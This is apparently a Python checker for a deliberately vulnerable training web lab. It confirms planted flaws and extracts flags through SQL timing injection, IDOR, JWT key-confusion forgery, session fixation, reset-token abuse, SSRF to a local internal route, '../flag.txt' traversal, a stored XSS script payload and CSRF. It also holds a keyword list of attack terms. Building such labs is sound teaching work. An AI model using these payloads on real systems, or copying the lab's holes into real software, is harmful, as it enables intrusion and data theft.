"""Verify that the intended web-lab vulnerabilities exist. This does not run the chain."""

import html
import json
import re
import secrets
import sys
import urllib.parse

from labclient import (
    ACCOUNTS,
    Browser,
    admin_claims,
    api_config,
    extract_flag,
    forge_hs256,
    public_key,
    reset_token,
    search_timing,
    timing_payload,
)


def require(condition, message):
    if not condition:
        raise AssertionError(message)


def check_time_blind():
    browser = Browser(user_agent="verify-time")
    browser.login("team-a")
    true_payload = timing_payload("1=1")
    false_payload = timing_payload("1=2")
    true_result, true_elapsed = search_timing(browser, true_payload)
    false_result, false_elapsed = search_timing(browser, false_payload)
    require(true_result.status == 200 and false_result.status == 200, "search injection returned an error")
    require(true_elapsed - false_elapsed > 0.1, f"no timing difference: true={true_elapsed:.3f}s false={false_elapsed:.3f}s")
    return {"true_seconds": round(true_elapsed, 3), "false_seconds": round(false_elapsed, 3)}


def check_idor():
    browser = Browser(user_agent="verify-idor")
    browser.login("team-a")
    result = browser.get_json("/api/orders/1002")
    require(result.status == 200, f"expected 200, got {result.status}")
    require(result.json and result.json.get("owner_id") == 2, "order owner was not team-b")
    require(extract_flag(result.json.get("delivery_note", "")), "no flag in team-b delivery note")
    return {"status": result.status, "owner_id": result.json["owner_id"]}


def check_jwt_confusion():
    browser = Browser(user_agent="verify-jwt")
    token, login = browser.api_login("team-a")
    require(login.status == 200, f"api login failed with {login.status}")
    config = api_config(browser)
    pem = public_key(browser)
    normal = browser.get_json(
        "/api/admin/flag", headers={"Authorization": f"Bearer {token}"}
    )
    require(normal.status == 403, f"normal team token got {normal.status}, expected 403")
    forged = forge_hs256(pem, admin_claims("team-a"), config["kid"])
    result = browser.get_json(
        "/api/admin/flag", headers={"Authorization": f"Bearer {forged}"}
    )
    require(result.status == 200, f"forged token got {result.status}")
    require(extract_flag(result.body), "no admin flag returned for forged token")
    return {"normal_status": normal.status, "forged_status": result.status, "kid": config["kid"]}


def check_session_fixation():
    attacker = Browser(user_agent="verify-attacker")
    sid = "verify-fixed-session-0123456789"
    opened = attacker.get("/?sid=" + sid)
    require(opened.status == 200, f"session seed request got {opened.status}")
    require(attacker.cookies.get("sid") == sid, "sid cookie was not adopted from query")
    victim = Browser(user_agent="verify-support-victim")
    victim.cookies = dict(attacker.cookies)
    login = victim.login("support")
    require(login.status == 200 and "Sign out" in login.body, "support victim login failed")
    result = attacker.get("/support/notes")
    require(result.status == 200, f"attacker session got {result.status}")
    require(extract_flag(result.body), "no support flag in hijacked session")
    return {"status": result.status, "session_cookie_present": bool(attacker.cookies.get("sid"))}


def check_reset_token():
    requester = Browser(user_agent="verify-reset-request")
    requester.get("/forgot-password")
    result = requester.post("/forgot-password", username="helpdesk")
    require(result.status == 200, f"forgot-password got {result.status}")
    token = reset_token("helpdesk")
    resetter = Browser(user_agent="verify-reset-use")
    page = resetter.get("/reset-password/" + token)
    require(page.status == 200, f"reset page got {page.status}")
    changed = resetter.post("/reset-password/" + token, password="helpdesk-verify-pass")
    require(changed.status == 200, f"reset submit got {changed.status}")
    account = Browser(user_agent="verify-reset-login")
    login = account.login("helpdesk", "helpdesk-verify-pass")
    require(login.status == 200 and "Sign out" in login.body, "reset password login failed")
    notes = account.get("/support/reset-notes")
    require(notes.status == 200 and extract_flag(notes.body), "no reset flag")
    # Put the seeded password back so the fixture remains reusable.
    try:
        requester2 = Browser(user_agent="verify-reset-request")
        requester2.get("/forgot-password")
        requester2.post("/forgot-password", username="helpdesk")
        token2 = reset_token("helpdesk")
        resetter2 = Browser(user_agent="verify-reset-restore")
        resetter2.get("/reset-password/" + token2)
        resetter2.post("/reset-password/" + token2, password=ACCOUNTS["helpdesk"])
    except Exception:
        pass
    return {"status": notes.status, "token_length": len(token)}


def check_ssrf():
    browser = Browser(user_agent="verify-ssrf")
    browser.login("team-a")
    target = urllib.parse.quote("http://127.0.0.1:8000/internal/flag", safe="")
    result = browser.get("/api/fetch?url=" + target)
    require(result.status == 200, f"ssrf fetch got {result.status}")
    require(extract_flag(result.body), "no internal flag returned")
    direct = browser.get("/internal/flag")
    require(direct.status == 404, f"internal route should be blocked by nginx, got {direct.status}")
    return {"fetch_status": result.status, "direct_status": direct.status}


def check_path_traversal():
    browser = Browser(user_agent="verify-traversal")
    browser.login("team-a")
    result = browser.get("/api/file?name=" + urllib.parse.quote("../flag.txt"))
    require(result.status == 200, f"traversal got {result.status}")
    require(extract_flag(result.body), "no traversal flag returned")
    return {"status": result.status}


def check_stored_xss():
    browser = Browser(user_agent="verify-xss")
    browser.login("team-a")
    product = browser.get("/product/1")
    require(product.status == 200, f"product page got {product.status}")
    marker = "v_" + secrets.token_hex(4)
    payload = f"<script>window.{marker}=1</script>"
    submitted = browser.post("/product/1/review", body=payload)
    require(submitted.status == 200, f"review submit got {submitted.status}")
    rendered = browser.get("/product/1")
    require(payload in rendered.body, "stored review was escaped or missing")
    return {"status": rendered.status, "marker": marker}


def check_csrf_grant():
    browser = Browser(user_agent="verify-csrf")
    browser.login("admin")
    result = browser.get("/admin/grant?team=team-a")
    require(result.status == 200, f"grant got {result.status}")
    require(extract_flag(result.body), "no csrf flag returned by grant")
    return {"status": result.status}


def check_health():
    browser = Browser(user_agent="verify-health")
    health = browser.get("/healthz")
    require(health.status == 200, f"health got {health.status}")
    login = browser.login("team-a")
    require(login.status == 200 and "Sign out" in login.body, "team-a login failed")
    board = browser.get("/challenges")
    require(board.status == 200 and "Contract board" in board.body, "contract board missing")
    require("Contract 01" in board.body, "contract listing missing")
    return {"health": health.status, "contracts": board.status}


FORBIDDEN_UI_TERMS = (
    "sql",
    "injection",
    "idor",
    "jwt",
    "fixation",
    "ssrf",
    "traversal",
    "csrf",
    "xss",
    "cross-site",
    "vulnerab",
    "exploit",
    "attack",
    "less guarded",
    "admin-only",
    "admin bot",
    "without escaping",
    "no form token",
    "time-blind",
    "jwt confusion",
    "session fixation",
    "predictable reset",
    "internal fetch",
    "stored xss",
    "receipt idor",
    "pg_sleep",
)


def _visible_text(body):
    body = re.sub(r"<script\b[^>]*>.*?</script>", " ", body, flags=re.I | re.S)
    body = re.sub(r"<style\b[^>]*>.*?</style>", " ", body, flags=re.I | re.S)
    body = re.sub(r"<!--.*?-->", " ", body, flags=re.S)
    body = re.sub(r"<[^>]+>", " ", body)
    return html.unescape(body).lower()


def check_ui_disclosure():
    pages = []

    public = Browser(user_agent="verify-ui-public")
    for path in ("/login", "/forgot-password"):
        pages.append((path, public.get(path)))

    team = Browser(user_agent="verify-ui-team")
    require(team.login("team-a").status == 200, "team-a login failed for UI check")
    for path in ("/", "/challenges", "/product/1", "/orders", "/orders/1001"):
        pages.append((path, team.get(path)))

    admin = Browser(user_agent="verify-ui-admin")
    require(admin.login("admin").status == 200, "admin login failed for UI check")
    for path in ("/admin",):
        pages.append((path, admin.get(path)))

    support = Browser(user_agent="verify-ui-support")
    require(support.login("support").status == 200, "support login failed for UI check")
    for path in ("/support/notes", "/support/reset-notes"):
        pages.append((path, support.get(path)))

    checked = []
    for path, result in pages:
        require(result.status == 200, f"UI check {path} got {result.status}")
        text = _visible_text(result.body)
        hits = [term for term in FORBIDDEN_UI_TERMS if term in text]
        require(not hits, f"public UI {path} leaks {', '.join(hits)}")
        checked.append(path)
    return {"pages": checked}


CHECKS = [
    ("health", check_health),
    ("ui-disclosure", check_ui_disclosure),
    ("time-blind", check_time_blind),
    ("idor-receipt", check_idor),
    ("jwt-confusion", check_jwt_confusion),
    ("session-fixation", check_session_fixation),
    ("reset-token", check_reset_token),
    ("ssrf-internal", check_ssrf),
    ("path-traversal", check_path_traversal),
    ("stored-xss", check_stored_xss),
    ("csrf-grant", check_csrf_grant),
]


def main():
    results = []
    for name, fn in CHECKS:
        try:
            detail = fn()
            results.append({"check": name, "ok": True, "detail": detail})
        except Exception as error:
            results.append({"check": name, "ok": False, "error": f"{type(error).__name__}: {error}"})
    output = {"ok": all(item["ok"] for item in results), "checks": results}
    print(json.dumps(output, indent=2))
    return 0 if output["ok"] else 1


if __name__ == "__main__":
    sys.exit(main())
